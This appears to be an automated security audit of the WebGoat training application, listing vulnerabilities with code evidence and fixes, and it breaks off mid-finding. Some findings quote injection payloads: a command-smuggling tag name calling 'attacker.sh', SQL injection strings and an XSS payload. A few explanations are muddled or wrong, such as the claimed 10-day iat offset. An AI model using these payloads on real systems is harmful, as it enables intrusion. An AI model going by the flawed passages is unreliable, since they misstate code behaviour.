
## .github/workflows/build.yml

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] GitHub Actions script injection via untrusted `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is interpolated directly into the shell script, so a tag name containing shell metacharacters (e.g. `v1$a(id);curl attacker.sh`) executes arbitrary commands in the runner. The workflow is triggered by pushing a tag matching `v*`, which any user with write access (or via a compromised/compromising PR-merged tag) can create. The injected code runs with the `GITHUB_TOKEN` granted `contents: write` and `pull-requests: write`, allowing the attacker to push commits to `main`, tamper with releases, and exfiltrate the token. The same untrusted value is also injected at lines 30, 68, 71, 117, and 124. Fix by using the `env:` block to pass `github.ref_name` as an environment variable instead of direct interpolation.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (multiple RCE/deserialization CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates the security hardening introduced in 1.4.18 and is affected by numerous CVEs allowing arbitrary code execution via deserialization (e.g., CVE-2021-21344, CVE-2021-21346, CVE-2021-29505, CVE-2020-26258/26259). If any lesson or framework code unmarshals attacker-supplied XML with this version, an attacker can achieve remote code execution. The comment "do not update necessary for lesson" indicates the version is pinned intentionally, but the library ships in the production artifact. Upgrade to ≥1.4.20 and configure a strict security framework / allow-list.

_No other vulnerabilities found._ (Note: `commons-collections` 3.2.1 is only defined as a property and is not declared as a dependency; `jjwt` 0.9.1 is outdated but no concrete exploitable weakness is demonstrable from the POM alone.)

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization leading to arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes `taskAction` via `Runtime.getRuntime().exec()` during deserialization. An attacker who can supply a crafted serialized object (e.g., via an endpoint that accepts serialized Java data) controls `taskAction` and gains OS command execution. The guard is trivially bypassed: any command starting with `sleep` or `ping` and under 22 characters is executed — e.g. `ping 127.0.0.1; cat /etc/passwd` is too long, but `Runtime.exec` with a single string splits on whitespace without shell metacharacter interpretation; still, an attacker can invoke `ping` with attacker-controlled arguments (e.g. `ping <host>`), or on Windows-style argument handling execute arbitrary binaries, and the timestamp check is bypassed simply by serializing the object with a `requestedExecutionTime` within the last 10 minutes. Impact: remote code execution in the context of the application.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256 / CWE-261
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Using `NoOpPasswordEncoder` means user passwords are stored and verified without any hashing. Any database read access (SQL injection elsewhere, backup leak, log exposure) directly reveals all user credentials, and the same plaintext passwords are likely reused by users elsewhere. Impact: full credential compromise of all accounts.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled site-wide, an attacker can craft a page that triggers authenticated state-changing requests (lesson submissions, profile changes, admin actions via `/service/admin/**`) using the victim's session cookie. Combined with form login and session cookies, any POST is forgeable cross-origin.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes default protections (X-Content-Type-Options, cache-control, X-Frame-Options/CSP frame-ancestors, HSTS). The app becomes clickjackable (no frame-ancestors/XFO), responses may be MIME-sniffed, and authenticated pages can be cached by intermediaries. This amplifies any XSS present in lessons/plugins.

### [LOW] Unauthenticated Actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-16 (Improper Access Control configuration)
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints are publicly accessible without authentication. Depending on which actuators are enabled, this can leak environment details, configuration, and application internals (e.g., `/actuator/env`, `/actuator/health` details, `/actuator/beans`), aiding further attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: unauthenticated/unauthorized mass email deletion
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint takes no `Authentication` parameter and performs no ownership check — it calls `deleteAll()` on the entire repository, deleting every user's mailbox, not just the caller's. Any user (or anonymous user, if the route is not locked down in the security config, as the `null != authentication ? ... : "anonymous"` fallbacks elsewhere suggest anonymous access is tolerated) can wipe all mail for all users, breaking lesson flows that depend on delivered email and destroying other users' data.

### [HIGH] Missing authorization on email send: arbitrary recipient spoofing
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-282 / CWE-284 (Improper Authorization)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint accepts a fully attacker-controlled `Email` object and persists it without verifying the caller's identity or restricting the `recipient` (or sender) fields. Any authenticated user can POST an email addressed to any other user's username, causing it to appear in that victim's mailbox via `/mail` (which queries by recipient name). This enables cross-user phishing/social-engineering within the application — e.g., forging "password reset" style emails that lessons and users treat as trusted — and there is no CSRF protection evident for this state-changing POST.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. A username containing a double quote followed by SQL (e.g. `foo" ; DROP SCHEMA x; --` or `a" authorization dba; <arbitrary SQL>; --`) breaks out of the quoted identifier and allows arbitrary SQL execution against the database. Since `addUser` accepts attacker-supplied usernames, any user able to register can inject SQL. Impact: full database manipulation/exfiltration depending on DBA privileges.

### [HIGH] Passwords stored in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
 * the new (plain-text) password – stored as-is because WebGoat uses
 * {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
public void resetPassword(String username, String newPassword) {
  ...
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The new password is persisted unhashed (the Javadoc explicitly states `NoOpPasswordEncoder` is used). Anyone with database read access (e.g., via the SQL injection above, a backup leak, or another vulnerability) obtains every user's plaintext credential, enabling account takeover and credential reuse attacks. Passwords should be hashed with a strong adaptive hash (BCrypt/Argon2).

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security question verification bypass via parameter key manipulation
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}
```
- **Explanation**: The answer checks are only enforced when the map contains the exact keys `secQuestion0` and `secQuestion1`. The only other constraint is that the submitted map has exactly 2 entries (line 59). An attacker who knows the target `userId` can submit any two parameters with different names (e.g., `secQuestion2=anything&secQuestion3=anything`); neither `containsKey` check triggers, both `if` blocks are skipped, and `verifyAccount` returns `true`, bypassing the account-verification (password-reset) step without knowing the security answers. Additionally, the `userId` parameter is never used to look up the questions (the hardcoded `verifyUserId` store is always checked), so verification is not tied to the account being verified — a broken access control issue (CWE-639) allowing verification of any user account.

### [LOW] Hardcoded security answers in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:18-19`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
userSecQuestions.put("secQuestion0", "Dr. Watson");
userSecQuestions.put("secQuestion1", "Baker Street");
```
- **Explanation**: The verification answers are hardcoded and shipped with the application, so anyone with access to the source or the deployed artifact (e.g., decompiling the JAR) can read the answers and pass verification for the account.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string-concatenated query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user-controlled `username_login` and `password_login` parameters are concatenated directly into the SQL string instead of being bound via `?` placeholders. An attacker can bypass authentication by sending `password_login` = `' OR '1'='1` (with `username_login` = `Larry`), making the WHERE clause always true. On a successful match the endpoint returns the challenge flag (`flags.getFlag(5)`), so the injection directly leaks the secret flag. Depending on the database, stacked queries or UNION-based injection could also be used to exfiltrate other data. The fix is to parameterize: `where userid = ? and password = ?` with `statement.setString(1, username_login)` etc.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent (e=3) allowed in key generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key generator randomly selects the public exponent from the Fermat primes, including `e = 3`, `5`, and `17`. Small exponents such as 3 are known to enable signature forgery attacks (e.g., Bleichenbacher's e=3 signature forgery against implementations that do not fully verify PKCS#1 padding) and make the keys weaker in practice. The exponent should be fixed to 65537 (`FERMAT_PRIMES[4]`) rather than chosen randomly from the array.

### [LOW] Signature material logged in plaintext
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```
log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The generated RSA signature over the message is written to logs at INFO level. Since the lesson signs user-controlled messages with a private key, logged signatures can be harvested from log files and replayed to pass verification checks, undermining the signature mechanism. Signatures (and any signed material) should not be logged.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Use of cryptographically broken MD5 hash
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
```
- **Explanation**: MD5 is a broken hash function with known collision and preimage weaknesses. Any code that relies on MD5 for integrity or password storage can be attacked via collision or fast brute-force attacks (billions of guesses/sec on GPUs). Note: this is part of an intentionally vulnerable lesson, but the pattern is a real crypto misuse if reused in production code.

### [LOW] Hardcoded weak secret dictionary and predictable secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
...
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: The "secrets" are hardcoded, trivially guessable values, and are selected with a non-cryptographic `java.util.Random` seeded by current time, making the choice predictable. An attacker who obtains an unsalted MD5/SHA-256 hash can crack it instantly via dictionary lookup, defeating any security depending on these values.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Deserialization of User-Controlled Data
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint passes an attacker-supplied, Base64-encoded parameter directly into native Java `ObjectInputStream.readObject()`. Deserialization occurs before any type check, so any gadget class on the application classpath can be triggered during `readObject()` itself. Notably, the imported `org.dummy.insecure.framework.VulnerableTaskHolder` is a known gadget whose `readObject()` executes an arbitrary OS command (`Runtime.exec` on its `task` field), giving unauthenticated remote code execution. The `instanceof VulnerableTaskHolder` check after deserialization provides no protection, and the delay-based checks (3–7 s) only gate the lesson's success flag, not the exploit. The input should be deserialized with a strict allowlist filter (e.g., ObjectInputFilter) or a safe format instead.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, sequential session IDs enabling session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-344 (Use of Invariant Value in Session ID) / CWE-330
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a monotonically incrementing counter seeded with a non-cryptographic `java.util.Random`, concatenated with the current epoch millisecond. An attacker who obtains one valid session ID can trivially derive neighboring valid IDs (increment/decrement the counter, adjust the timestamp) and brute-force other users' sessions. The `sessions.contains(...)` check at line 41 then authenticates any request presenting a guessed ID, leading to full session hijacking. A CSPRNG (`SecureRandom`) with high-entropy tokens should be used instead.

### [HIGH] Probabilistic authentication grants authenticated sessions to unauthenticated users
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:28,50,55-61`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
...
authorizedUserAutoLogin();
...
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: On every authentication attempt that does not present a valid session ID, the provider randomly marks the caller as authenticated with 25% probability and stores the session as valid. No credentials are ever verified. An attacker simply needs to send repeated unauthenticated requests; on average within a few attempts they receive an authenticated session, completely bypassing authentication.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – missing authorization on profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an arbitrary `userId` path parameter and a JSON body containing `role` and `color`, and persists the profile without ever verifying that the target `userId` matches the authenticated user (`authUserId` is read but never enforced as an authorization check). Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile, including setting an arbitrary role value — a broken access control / IDOR allowing unauthorized modification of other users' data and potential privilege escalation. (Note: this is intentional, as WebGoat is a deliberately vulnerable training application.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint takes a user-supplied `userId` path parameter and returns the profile data for that ID without verifying that the authenticated user is authorized to view it. Any authenticated user who can reach `/IDOR/profile/{userId}` can enumerate or guess other users' IDs (e.g., `2342388`) and retrieve their profile contents — a classic broken object-level authorization (IDOR) flaw. The code even contains a comment acknowledging the missing horizontal access control check. Impact: unauthorized disclosure of other users' personal profile data. (Note: this is the intentionally vulnerable lesson code in WebGoat; in a real application this pattern would be a serious access-control vulnerability.)

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user password and the HS512 JWT signing secret are hardcoded in source. Anyone with access to the code (or the compiled artifact) can authenticate as Jerry and forge arbitrary JWTs — including tokens with `admin: true` or `user: Tom` — which are accepted by both `/JWT/refresh/checkout` and `/JWT/refresh/newToken`, fully bypassing authentication and authorization.

### [HIGH] Refresh token generated with weak, non-cryptographic randomness
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:76`
- **CWE**: CWE-330
- **Evidence**:
```java
String refreshToken = RandomStringUtils.randomAlphabetic(20);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` uses a non-cryptographic PRNG (`java.util.Random`) and only 26 possible characters, giving ~94 bits nominal but predictable from observed outputs since `Random` is seeded predictably. An attacker who obtains one or a few refresh tokens can predict subsequent tokens and redeem them at `/JWT/refresh/newToken` to mint access tokens for arbitrary users. A CSPRNG (`SecureRandom`) should be used.

### [MEDIUM] Refresh tokens are never bound to the user and never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131-133`
- **CWE**: CWE-613
- **Evidence**:
```java
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
```
- **Explanation**: The refresh token is a global, unbounded-lifetime list with no binding to the user or the presented JWT. Any valid refresh token (e.g., leaked from Jerry's session) can be redeemed together with any JWT — even an expired one (the `ExpiredJwtException` branch at line 124-126 still accepts the token) — to obtain fresh access tokens for the user named in that token. There is no expiry, rotation binding, or per-user scoping, so a single leaked refresh token grants indefinite token minting.

### [LOW] Access token issued with future `iat` and no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613
- **Evidence**:
```java
.setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The access token is issued with an issued-at date 10 days in the future and no `exp` claim, so tokens never expire and bear a nonsensical timestamp, undermining any token-lifetime controls on consumers of the token.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Weak, hardcoded JWT signing secret chosen from a tiny wordlist
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC-SHA256 signing key is one of only five hardcoded dictionary words, base64-encoded. An attacker who obtains any token (e.g., from `/JWT/secret/gettoken`) can brute-force the secret offline in seconds (the base64 encoding of a known wordlist is trivially enumerable). Once the secret is recovered, the attacker can forge arbitrary JWTs — including setting `username` to `WebGoat` to pass the check at line 70 — achieving full authentication bypass for any user of tokens signed with this key. Secrets should be generated cryptographically at random (e.g., `SecureRandom`, ≥256 bits) and stored securely, not derived from a fixed wordlist.

### [LOW] Reflected exception message in failed login response
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: The raw exception message from JWT parsing is echoed back to the client. Depending on the library and container, this can leak internal details (key/class names, parsing internals) that aid an attacker in crafting forged tokens or fingerprinting the vulnerable jjwt version. Error details should be logged server-side, not returned to the user.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly visible constant (Base64 of the string "victory"). Anyone with access to the source (or who guesses the weak secret) can forge arbitrary JWTs, including setting `"admin": "true"` to invoke `resetVotes` (line 202) or impersonating any valid user to cast votes. Base64 encoding is not encryption; the key provides no security.

### [MEDIUM] JWT issued without expiration claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The token contains no `exp` claim, so it never expires. A leaked/stolen token grants permanent access to the voting API. Additionally, the `iat` is set 10 days in the future, which breaks any downstream freshness validation based on issued-at time.

### [LOW] Session cookie set without HttpOnly/Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is added without `HttpOnly` or `Secure` attributes, making it readable by JavaScript (stealable via XSS) and transmittable over plaintext HTTP.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes from the attacker-controlled JWT header and is concatenated directly into a SQL query. An attacker crafts a token whose header contains e.g. `"kid": "x' UNION SELECT '<base64-secret>' FROM ...--"` to make the resolver return a key they know, then signs a forged token with `username: Tom` to pass verification (or uses `UNION SELECT ''` to force a known key). Additionally, the raw SQL exception message is reflected back to the user at line 88 (`failed(this).output(errorMessage[0])`), enabling error-based SQL injection to exfiltrate database contents. Impact: authentication bypass of the JWT signature check and database data exposure. Use parameterized queries (`PreparedStatement`) and never reflect raw SQL errors.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive password written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated admin password is written to the application log (merely Base64-encoded, which is trivially reversible). Any attacker with access to log files, log aggregation systems, or a log-injection/log-bleeding vector can recover the admin credential and authenticate as Admin via the `/LogSpoofing/log-bleeding` endpoint. Secrets should never be logged; if logging is required for a challenge, it must be clearly isolated and the credential rotated.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML injection / log spoofing via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs) / CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The user-supplied `username` is embedded into log output with newlines converted to `<br/>` and only `<p>`/`<div>` tags blocked. An attacker can inject arbitrary HTML/script tags (e.g. `<script>`, `<img src=x onerror=...>`) or forged log lines (e.g. `[INFO] User admin logged in successfully`) into the log view. When the log entries are rendered in the browser, this results in stored/reflected XSS or spoofed log entries that can mislead administrators. The blocklist of only two tags is trivially bypassed.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash exposed to admin view and weak password hashing scheme
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:25-38`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
...
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The class computes a hash directly from the user's plaintext password using a single fast SHA-256 digest with a static, predictable, short salt (no per-user random salt, no key stretching). Any attacker who obtains these hashes (e.g., from a database dump or the admin "display user" endpoint this DTO feeds) can crack them at billions of guesses per second with commodity hardware, since the salt is shared and guessable. Additionally, the resulting hash is stored on a display object intended for admin viewing of user attributes, exposing a password-verifiable value through the admin UI/API and increasing the surface for sensitive data leakage. Passwords should be hashed with a memory-hard, salted KDF such as bcrypt, scrypt, or Argon2, and password verifiers should never be included in display DTOs.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Broken access control — user creation endpoint lacks authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-84`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
```
- **Explanation**: `addUser` accepts an arbitrary `User` object from the request body and persists it without any authentication/authorization check — any authenticated (or possibly unauthenticated, depending on global config) user can create accounts, including admin accounts, by simply POSTing JSON to `/access-control/users` or `/access-control/users-admin-fix`. The admin-only check present in `usersFixed` is entirely absent here, so the "fixed" admin endpoint is also writable by non-admins. Impact: privilege escalation via creation of an admin user.

### [MEDIUM] Exposure of password hashes with a hardcoded, public salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43,57,70`
- **CWE**: CWE-916 / CWE-798
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
...
.map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
...
.map(user -> new DisplayUser(user, PASSWORD_SALT_ADMIN))
```
